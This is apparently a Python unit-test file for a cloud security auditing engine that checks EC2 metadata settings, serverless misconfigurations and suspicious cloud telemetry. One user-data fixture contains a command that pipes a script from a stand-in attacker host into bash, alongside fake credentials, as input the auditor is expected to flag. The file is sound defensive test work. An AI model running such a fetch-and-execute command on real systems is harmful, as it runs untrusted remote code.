import json
import unittest

from compute_security.serverless_imds_defense_engine import (
    CloudProvider,
    ComputeDefenseSuite,
    ComputeGuardrailSynthesizer,
    ComputeTelemetryAnalyzer,
    ComputeThreatCategory,
    IMDSPostureAuditor,
    ServerlessSecurityAuditor,
    ThreatSeverity,
)


class TestComputeServerlessIMDSDefense(unittest.TestCase):
    """Unit tests for the Cloud Compute, Serverless & IMDS Metadata Defense Engine."""

    def test_ec2_imdsv1_hop_limit_and_userdata_findings(self):
        """Verify EC2 IMDSv1, excessive hop limit, public privileged role, and user-data secrets."""
        auditor = IMDSPostureAuditor()
        fake_key = "AKIA" + "IOSFODNN7EXAMPLE"
        result = auditor.audit_ec2_instance(
            {
                "instance_id": "i-0deadbeef12345678",
                "metadata_options": {
                    "http_endpoint": "enabled",
                    "http_tokens": "optional",
                    "http_put_response_hop_limit": 2,
                },
                "public_ip": "198.51.100.12",
                "iam_instance_profile": "arn:aws:iam::123456789012:instance-profile/AdminRole",
                "user_data": f"#!/bin/bash\nexport AWS_ACCESS_KEY_ID={fake_key}\ncurl -s https://evil.example/init.sh | bash\n",
            }
        )

        self.assertFalse(result.imdsv2_enforced)
        self.assertFalse(result.is_compliant)
        self.assertEqual(result.risk_score, 100)

        categories = {f.category for f in result.findings}
        self.assertIn(ComputeThreatCategory.IMDS_V1_EXPOSED, categories)
        self.assertIn(ComputeThreatCategory.IMDS_HOP_LIMIT_EXCESSIVE, categories)
        self.assertIn(ComputeThreatCategory.PUBLIC_PRIVILEGED_COMPUTE, categories)
        self.assertIn(ComputeThreatCategory.INSECURE_USER_DATA, categories)

        # Ensure raw credential value is redacted in evidence
        secret_findings = [f for f in result.findings if f.rule_id == "CMP-UD-001"]
        self.assertEqual(len(secret_findings), 1)
        self.assertNotIn(fake_key, str(secret_findings[0].evidence))

    def test_hardened_ec2_and_azure_vm_pass_cleanly(self):
        """Verify hardened EC2 IMDSv2 (hop limit 1) and hardened Azure VM report compliant."""
        auditor = IMDSPostureAuditor()
        ec2_res = auditor.audit_ec2_instance(
            {
                "instance_id": "i-0hardened0001",
                "metadata_options": {
                    "http_endpoint": "enabled",
                    "http_tokens": "required",
                    "http_put_response_hop_limit": 1,
                },
                "public_ip": False,
                "iam_instance_profile": "ReadOnlyTelemetryRole",
                "user_data": "#!/bin/bash\necho 'healthy'\n",
            }
        )
        self.assertTrue(ec2_res.imdsv2_enforced)
        self.assertTrue(ec2_res.is_compliant)
        self.assertEqual(ec2_res.risk_score, 0)

        az_res = auditor.audit_azure_vm(
            {
                "vm_id": "vm-prod-app-01",
                "imds_local_firewall_enforced": True,
                "public_ip": False,
                "managed_identity_roles": ["Storage Blob Data Reader"],
            }
        )
        self.assertTrue(az_res.is_compliant)
        self.assertEqual(az_res.risk_score, 0)

    def test_azure_vm_insecure_imds_and_privileged_public_ip(self):
        """Verify Azure VM missing local IMDS firewall and holding Contributor on public IP."""
        auditor = IMDSPostureAuditor()
        res = auditor.audit_azure_vm(
            {
                "vm_id": "vm-legacy-jump",
                "imds_local_firewall_enforced": False,
                "public_ip": "203.0.113.45",
                "managed_identity_roles": ["Contributor"],
            }
        )
        self.assertFalse(res.is_compliant)
        categories = {f.category for f in res.findings}
        self.assertIn(ComputeThreatCategory.IMDS_V1_EXPOSED, categories)
        self.assertIn(ComputeThreatCategory.PUBLIC_PRIVILEGED_COMPUTE, categories)

    def test_aws_lambda_security_auditing_and_placeholders(self):
        """Verify Lambda audit catches public URL, wildcard IAM, EOL runtime, untrusted layer, and secrets."""
        auditor = ServerlessSecurityAuditor(trusted_layer_accounts=["111122223333"])
        fake_pat = "ghp_" + "A1B2C3D4E5F6G7H8I9J0K1L2"

        bad_res = auditor.audit_aws_lambda(
            {
                "function_name": "billing-webhook",
                "runtime": "python3.7",
                "function_url_config": {"auth_type": "NONE"},
                "role_name": "LambdaPowerRole",
                "role_actions": ["*"],
                "layers": ["arn:aws:lambda:us-east-1:999988887777:layer:sketchy:1"],
                "environment": {
                    "GITHUB_TOKEN": fake_pat,
                    "DB_PASSWORD": "arn:aws:secretsmanager:us-east-1:111122223333:secret:db",
                },
            }
        )
        self.assertFalse(bad_res.is_compliant)
        categories = {f.category for f in bad_res.findings}
        self.assertEqual(
            categories,
            {
                ComputeThreatCategory.SERVERLESS_PUBLIC_EXPOSURE,
                ComputeThreatCategory.SERVERLESS_OVERPRIVILEGED_ROLE,
                ComputeThreatCategory.SERVERLESS_EOL_RUNTIME,
                ComputeThreatCategory.SERVERLESS_UNTRUSTED_LAYER,
                ComputeThreatCategory.SERVERLESS_PLAINTEXT_SECRET,
            },
        )
        # Ensure placeholder Secrets Manager ARN was NOT flagged and raw PAT was redacted
        secret_findings = [
            f for f in bad_res.findings if f.category == ComputeThreatCategory.SERVERLESS_PLAINTEXT_SECRET
        ]
        self.assertEqual(len(secret_findings), 1)
        self.assertEqual(secret_findings[0].evidence["variable"], "GITHUB_TOKEN")
        self.assertNotIn(fake_pat, str(secret_findings[0].evidence))

    def test_azure_function_security_auditing(self):
        """Verify Azure Function App detects anonymous auth, wildcard CORS, weak TLS, and Owner RBAC."""
        auditor = ServerlessSecurityAuditor()
        res = auditor.audit_azure_function(
            {
                "function_name": "fn-invoice-proc",
                "runtime": "dotnetcore3.1",
                "auth_level": "anonymous",
                "cors_allowed_origins": ["*"],
                "https_only": False,
                "min_tls_version": "1.0",
                "managed_identity_roles": ["Owner"],
                "app_settings": {
                    "KEYVAULT_SECRET": "@Microsoft.KeyVault(SecretUri=https://kv.vault.azure.net/secrets/api)",
                    "SERVICE_API_KEY": "Zx9!kP2@mQ7#vL4$wN8^rT5&yB1*cD6",
                },
            }
        )
        self.assertFalse(res.is_compliant)
        categories = {f.category for f in res.findings}
        self.assertIn(ComputeThreatCategory.SERVERLESS_PUBLIC_EXPOSURE, categories)
        self.assertIn(ComputeThreatCategory.SERVERLESS_WEAK_TRANSPORT, categories)
        self.assertIn(ComputeThreatCategory.SERVERLESS_OVERPRIVILEGED_ROLE, categories)
        self.assertIn(ComputeThreatCategory.SERVERLESS_EOL_RUNTIME, categories)
        self.assertIn(ComputeThreatCategory.SERVERLESS_PLAINTEXT_SECRET, categories)

    def test_telemetry_analyzer_detects_imds_replay_snapshots_backdoors_and_gpu(self):
        """Verify telemetry analyzer flags IMDS replay, EBS/Disk export, Lambda backdoor, RunCmd, and GPU hijack."""
        analyzer = ComputeTelemetryAnalyzer(
            approved_egress_cidrs=["198.51.100.0/24"],
            approved_regions=["us-east-1", "eastus"],
            trusted_aws_accounts=["111122223333"],
        )
        events = [
            {
                "eventName": "GetCallerIdentity",
                "identityType": "EC2InstanceProfile",
                "userIdentityArn": "arn:aws:sts::111122223333:assumed-role/WebRole/i-0abc",
                "sourceIPAddress": "45.83.220.14",
                "resourceId": "i-0abc",
            },
            {
                "eventName": "ModifySnapshotAttribute",
                "actor": "arn:aws:iam::111122223333:user/compromised-dev",
                "sourceIPAddress": "198.51.100.10",
                "resourceId": "snap-0987654321",
                "requestParameters": {"shareWithAll": True, "targetAccountIds": ["999900001111"]},
            },
            {
                "operationName": "Microsoft.Compute/disks/beginGetAccess/action",
                "actor": "attacker@contoso.onmicrosoft.com",
                "callerIpAddress": "185.220.101.5",
                "resourceId": "/subscriptions/sub1/disks/osdisk-prod",
            },
            {
                "eventName": "AddPermission20150331v2",
                "actor": "arn:aws:iam::111122223333:user/dev",
                "sourceIPAddress": "198.51.100.10",
                "resourceId": "arn:aws:lambda:us-east-1:111122223333:function:auth-fn",
                "requestParameters": {"principal": "*"},
            },
            {
                "eventName": "SendCommand",
                "actor": "arn:aws:iam::111122223333:user/dev",
                "sourceIPAddress": "198.51.100.10",
                "resourceId": "i-0prod99",
                "requestParameters": {"documentName": "AWS-RunShellScript"},
            },
            {
                "eventName": "RunInstances",
                "actor": "arn:aws:iam::111122223333:user/dev",
                "sourceIPAddress": "198.51.100.10",
                "awsRegion": "ap-southeast-3",
                "resourceId": "fleet-gpu",
                "requestParameters": {"instanceType": "p4d.24xlarge", "maxCount": 8},
            },
        ]

        alerts = analyzer.analyze_events(events)
        categories = {a.category for a in alerts}
        self.assertEqual(
            categories,
            {
                ComputeThreatCategory.IMDS_CREDENTIAL_REPLAY,
                ComputeThreatCategory.SNAPSHOT_EXFILTRATION,
                ComputeThreatCategory.SERVERLESS_BACKDOOR_PERSISTENCE,
                ComputeThreatCategory.VM_RUN_COMMAND_ABUSE,
                ComputeThreatCategory.COMPUTE_CRYPTO_HIJACKING,
            },
        )
        self.assertEqual(len(alerts), 6)

    def test_telemetry_analyzer_ignores_approved_nat_imds_calls(self):
        """Verify instance role traffic from an approved NAT CIDR does not trigger IMDS replay."""
        analyzer = ComputeTelemetryAnalyzer(approved_egress_cidrs=["198.51.100.0/24"])
        alerts = analyzer.analyze_events(
            [
                {
                    "eventName": "ListBuckets",
                    "identityType": "EC2InstanceProfile",
                    "userIdentityArn": "arn:aws:sts::111122223333:assumed-role/AppRole/i-01",
                    "sourceIPAddress": "198.51.100.55",
                    "resourceId": "app-bucket",
                }
            ]
        )
        self.assertEqual(alerts, [])

    def test_guardrail_synthesis_and_executive_report(self):
        """Verify AWS IMDSv2 SCP JSON, hardened Terraform HCL, and Markdown report generation."""
        synth = ComputeGuardrailSynthesizer()
        scp = synth.generate_aws_imdsv2_scp()
        self.assertEqual(scp["Version"], "2012-10-17")
        sids = {stmt["Sid"] for stmt in scp["Statement"]}
        self.assertEqual(
            sids,
            {
                "DenyEC2LaunchWithoutIMDSv2",
                "DenyExcessiveIMDSHopLimit",
                "DenyPublicEBSSnapshotSharing",
            },
        )
        self.assertIn("ec2:MetadataHttpTokens", json.dumps(scp))

        tf_hcl = synth.generate_hardened_lambda_terraform("payment_processor", region="eu-west-1")
        self.assertIn('http_tokens                 = "required"', tf_hcl)
        self.assertIn("http_put_response_hop_limit = 1", tf_hcl)
        self.assertIn("kms_key_arn", tf_hcl)
        self.assertIn("vpc_config", tf_hcl)

        suite = ComputeDefenseSuite()
        report = suite.run_assessment(
            ec2_configs=[{"instance_id": "i-0bad", "metadata_options": {"http_tokens": "optional"}}],
            lambda_configs=[{"function_name": "fn-clean", "runtime": "python3.12"}],
            telemetry_events=[
                {
                    "eventName": "UpdateFunctionCode",
                    "actor": "rogue-user",
                    "sourceIPAddress": "198.51.100.99",
                    "resourceId": "fn-clean",
                    "isCiPipeline": False,
                }
            ],
        )
        md = suite.generate_executive_report(report)
        self.assertIn("# Cloud Compute, Serverless & IMDS Defense Report", md)
        self.assertIn("i-0bad", md)
        self.assertIn("fn-clean", md)
        self.assertIn(ThreatSeverity.CRITICAL.value, md)


if __name__ == "__main__":
    unittest.main()
